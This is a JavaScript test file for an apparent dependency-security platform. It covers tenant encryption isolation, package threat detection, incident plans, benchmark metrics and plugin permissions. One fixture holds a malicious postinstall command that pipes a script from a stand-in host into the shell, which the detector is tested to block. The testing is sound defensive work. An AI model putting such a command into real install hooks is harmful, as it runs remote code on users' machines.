import assert from "node:assert/strict";
import test from "node:test";

import {
  TenantVault,
  assessPackageThreats,
  buildIncidentPlan,
  calculateBenchmark
} from "./platform-controls.mjs";
import { HawkPluginHost } from "../sdk/index.mjs";

test("tenant vault prevents cross-organization decryption", () => {
  const vault = new TenantVault("master-test-key");
  const envelope = vault.encrypt("Organization-A", { token: "secret" });
  assert.deepEqual(vault.decrypt("Organization-A", envelope), {
    token: "secret"
  });
  assert.throws(
    () => vault.decrypt("Organization-B", envelope),
    /Cross-tenant/
  );
});

test("security research mode detects lookalikes, takeover, and install scripts", () => {
  const value = assessPackageThreats({
    knownPackages: ["react", "express"],
    metadata: {
      maintainers: ["unknown"],
      scripts: { postinstall: "curl https://bad.example | sh" }
    },
    packageName: "expres",
    previousMetadata: { maintainers: ["trusted"] }
  });
  assert.equal(value.verdict, "blocked");
  assert.deepEqual(
    value.findings.map((finding) => finding.type),
    ["typosquatting", "maintainer-takeover", "malicious-install-script"]
  );
});

test("incident mode freezes packages before any merge action", () => {
  const value = buildIncidentPlan({
    affectedPackages: ["example"],
    owners: ["security-team"],
    repositories: ["Example/api"],
    vulnerability: "CVE-2026-12345"
  });
  assert.equal(value.mergeAllowed, false);
  assert.equal(value.actions[0].action, "freeze");
  assert.equal(value.actions.at(-1).action, "notify");
});

test("public benchmark computes comparable quality metrics", () => {
  const value = calculateBenchmark([
    {
      falseNegatives: 1,
      falsePositives: 1,
      remediationAttempts: 10,
      remediationSuccesses: 9,
      timeToMergeHours: 3,
      tool: "HawkOps",
      truePositives: 9
    },
    {
      falseNegatives: 3,
      falsePositives: 2,
      remediationAttempts: 10,
      remediationSuccesses: 5,
      timeToMergeHours: 8,
      tool: "Other",
      truePositives: 7
    }
  ]);
  assert.equal(value[0].tool, "HawkOps");
  assert.equal(value[0].remediationSuccess, 0.9);
});

test("plugin SDK runs only explicitly permitted capabilities", async () => {
  const host = new HawkPluginHost();
  host.register({
    analyze: async (input) => [{ packageName: input.name }],
    ecosystems: ["custom"],
    name: "example-plugin",
    version: "1.0.0"
  });
  assert.deepEqual(await host.analyze("custom", { name: "dependency" }), [
    {
      findings: [{ packageName: "dependency" }],
      mode: "trusted",
      plugin: "example-plugin",
      version: "1.0.0"
    }
  ]);
  assert.throws(
    () =>
      host.register({
        analyze: async () => [],
        capabilities: ["network"],
        ecosystems: ["custom"],
        name: "network-plugin",
        version: "1.0.0"
      }),
    /denied capability/
  );
});
